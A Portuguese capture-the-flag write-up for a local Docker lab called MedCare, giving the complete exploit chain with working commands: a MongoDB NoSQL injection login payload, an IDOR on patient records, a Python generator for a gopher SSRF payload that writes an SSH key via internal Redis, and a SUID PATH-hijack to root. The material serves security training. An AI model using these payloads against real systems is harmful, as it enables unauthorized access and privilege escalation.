# MedCare — write-up completo

> **Spoiler:** este documento contém a resolução passo a passo do laboratório.
> Se você quer jogar, pare aqui e volte ao [`README.md`](./README.md).

A cadeia é:

```text
NoSQLi no login (r.souza)
  -> IDOR no prontuário (dra.helena)
  -> SSRF gopher para o Redis interno
  -> escrita de chave SSH em /home/www/.ssh/authorized_keys
  -> shell como www
  -> SUID /usr/local/bin/medsync (PATH hijack)
  -> root -> /root/flag.txt
```

Todas as etapas são determinísticas e não exigem brute force.

---

## 0. Subir o ambiente

```bash
docker compose up -d --build
docker compose ps
```

Aguarde o serviço `web` aparecer como `Up`. O portal fica em
<http://localhost:8080>.

Opcionalmente, para usar os vhosts do cenário:

```text
127.0.0.1 medcare.local api.medcare.local
```

---

## 1. Reconhecimento

Abra <http://localhost:8080> e navegue pelo portal. A página `/contato` lista:

- `r.souza@medcare.local` (recepção);
- `dra.helena@medcare.local` (coordenação clínica).

Acesse `/area`. O formulário de login é enviado por JavaScript. Inspecione
`/js/area.js` (DevTools → Sources, ou `curl`):

```bash
curl -s http://localhost:8080/js/area.js | sed -n '1,80p'
```

O código revela que o login chama a API com JSON:

```js
fetch('/api/login', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ usuario: usuario, senha: senha })
});
```

Também revela os endpoints usados pela área:

- `GET /api/pacientes`
- `GET /api/prontuario/:id`
- `POST /api/exames/importar`

E a página de importação informa que o importador aceita `gopher://` para
equipamentos PACS legados.

---

## 2. NoSQL injection no login

A API monta a consulta diretamente com o corpo JSON:

```js
db.collection('usuarios').findOne({ usuario: req.body.usuario, senha: req.body.senha })
```

Envie operadores do MongoDB no lugar dos valores. O usuário `dra.helena` tem
`senha: null` no seed, então `senha: { $ne: null }` casa apenas com `r.souza`.

```bash
curl -s -X POST http://localhost:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"usuario":{"$ne":null},"senha":{"$ne":null}}'
```

Resposta esperada (o token muda a cada sessão):

```json
{
  "token": "ci5zb3V6YQ....",
  "nome": "Rafael Souza",
  "cargo": "Recepção",
  "email": "r.souza@medcare.local"
}
```

Guarde o token:

```bash
TOKEN=$(curl -s -X POST http://localhost:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"usuario":{"$ne":null},"senha":{"$ne":null}}' | jq -r .token)
echo "$TOKEN"
```

> `jq` é opcional; você pode copiar o token manualmente.

**Evidência de sucesso:** a resposta contém um token válido e o nome
`Rafael Souza`.

---

## 3. IDOR no prontuário

Liste os pacientes com a sessão de `r.souza`:

```bash
curl -s http://localhost:8080/api/pacientes \
  -H "Authorization: Bearer $TOKEN" | jq
```

Saída (resumida):

```json
[
  { "id": 1, "nome": "Ana Beatriz Lima", "medico_responsavel": "Dra. Helena Duarte" },
  { "id": 2, "nome": "Carlos Mendes", "medico_responsavel": "Dr. Paulo Reis" },
  { "id": 3, "nome": "Helena Duarte", "medico_responsavel": "Dr. Paulo Reis" },
  { "id": 4, "nome": "João Pedro Alves", "medico_responsavel": "Dra. Helena Duarte" }
]
```

O endpoint de prontuário não verifica se o usuário autenticado pode acessar o
registro. Busque o prontuário da `dra.helena` (id `3`):

```bash
curl -s http://localhost:8080/api/prontuario/3 \
  -H "Authorization: Bearer $TOKEN" | jq
```

Resposta (trecho relevante):

```json
{
  "id": 3,
  "nome": "Helena Duarte",
  "prontuario": {
    "contato_interno": "dra.helena@medcare.local",
    "notas": "A fila de exames (PACS) usa Redis interno em redis:6379, sem autenticação. Rotina de sincronização medsync faz restore de backup em /var/backups/medcare.tar.gz."
  }
}
```

**Evidência de sucesso:** dados de `dra.helena` retornados para a sessão de
`r.souza`, incluindo o e-mail interno e a nota sobre `redis:6379`.

---

## 4. SSRF para o Redis e shell como `www`

O importador de exames busca a URL informada. Ele suporta `gopher://`, o que
permite falar RESP diretamente com o Redis interno (`redis:6379`).

### 4.1 Gerar a chave do atacante

```bash
ssh-keygen -t ed25519 -f /tmp/medcare-attacker -N ''
cat /tmp/medcare-attacker.pub
```

### 4.2 Montar o payload gopher

O Redis vai:

1. apontar o diretório de dump para `/home/www/.ssh`;
2. definir o nome do dump como `authorized_keys`;
3. desligar a compressão RDB (garante que a chave fique em texto no arquivo);
4. gravar a chave pública como valor;
5. executar `SAVE`.

Crie o gerador:

```bash
cat > /tmp/gen_gopher.py <<'PY'
import sys
import urllib.parse

pub = open(sys.argv[1]).read().strip()

def resp(*args):
    out = f'*{len(args)}\r\n'.encode()
    for a in args:
        b = a.encode() if isinstance(a, str) else a
        out += f'${len(b)}\r\n'.encode() + b + b'\r\n'
    return out

payload = b''
payload += resp('CONFIG', 'SET', 'dir', '/home/www/.ssh')
payload += resp('CONFIG', 'SET', 'dbfilename', 'authorized_keys')
payload += resp('CONFIG', 'SET', 'rdbcompression', 'no')
payload += resp('SET', 'pwn', '\n\n' + pub + '\n\n')
payload += resp('SAVE')

print('gopher://redis:6379/_' + urllib.parse.quote(payload.decode('latin1'), safe=''))
PY

python3 /tmp/gen_gopher.py /tmp/medcare-attacker.pub > /tmp/gopher_url.txt
head -c 120 /tmp/gopher_url.txt; echo
```

### 4.3 Enviar o payload pela SSRF

```bash
python3 - <<'PY'
import json
url = open('/tmp/gopher_url.txt').read().strip()
open('/tmp/import.json', 'w').write(json.dumps({'url': url}))
PY

curl -s -X POST http://localhost:8080/api/exames/importar \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  --data @/tmp/import.json
```

A resposta deve conter os `+OK` do Redis (o `SAVE` pode demorar alguns
segundos por causa do timeout da conexão gopher):

```json
{"ok":true,"resposta":"+OK\r\n+OK\r\n+OK\r\n+OK\r\n+OK\r\n"}
```

### 4.4 Entrar por SSH como `www`

```bash
ssh -i /tmp/medcare-attacker -p 2222 \
    -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    www@localhost
```

**Evidência de sucesso:** shell com o usuário `www`:

```bash
whoami
# www
```

---

## 5. Escalada de privilégio

Dentro da sessão `www`, procure binários SUID:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Saída relevante:

```text
/usr/local/bin/medsync
```

Inspecione o binário:

```bash
strings /usr/local/bin/medsync | grep -Ei 'tar|backup|restore'
```

Trecho:

```text
tar -xzf /var/backups/medcare.tar.gz -C /tmp/medsync-restore
```

O `medsync` é SUID root e chama `tar` pelo `PATH`. Faça o sequestro do `tar`:

```bash
cat > /tmp/tar <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
chmod +x /tmp/tar

PATH=/tmp:$PATH /usr/local/bin/medsync
ls -l /tmp/rootbash
```

Agora execute o bash SUID preservando os privilégios:

```bash
/tmp/rootbash -p
```

**Evidência de sucesso:**

```bash
id
# uid=1001(www) gid=1001(www) euid=0(root) groups=1001(www)
```

Leia a flag:

```bash
cat /root/flag.txt
```

```text
MEDCARE{r3d1s_2_ssh_2_r00t_4nd_b4ckup}
```

Alternativa mais direta (sem shell root): o `tar` falso pode copiar a flag:

```bash
cat > /tmp/tar <<'EOF'
#!/bin/sh
cat /root/flag.txt > /tmp/flag.txt
chmod 644 /tmp/flag.txt
EOF
chmod +x /tmp/tar
PATH=/tmp:$PATH /usr/local/bin/medsync
cat /tmp/flag.txt
```

---

## 6. Limpeza

```bash
docker compose down -v
```

O `-v` remove os volumes do MongoDB e das chaves SSH. Uma nova subida recria o
estado inicial.

---

## Resumo das evidências

| Etapa | Evidência |
|-------|-----------|
| NoSQLi | `POST /api/login` retorna token e `Rafael Souza` |
| IDOR | `GET /api/prontuario/3` retorna dados de `dra.helena` |
| SSRF/Redis | resposta `+OK` do Redis e chave gravada em `authorized_keys` |
| Shell | `ssh www@localhost -p 2222` autentica com a chave do atacante |
| Privesc | `find -perm -4000` acha `medsync`; PATH hijack gera root |
| Flag | `/root/flag.txt` = `MEDCARE{r3d1s_2_ssh_2_r00t_4nd_b4ckup}` |
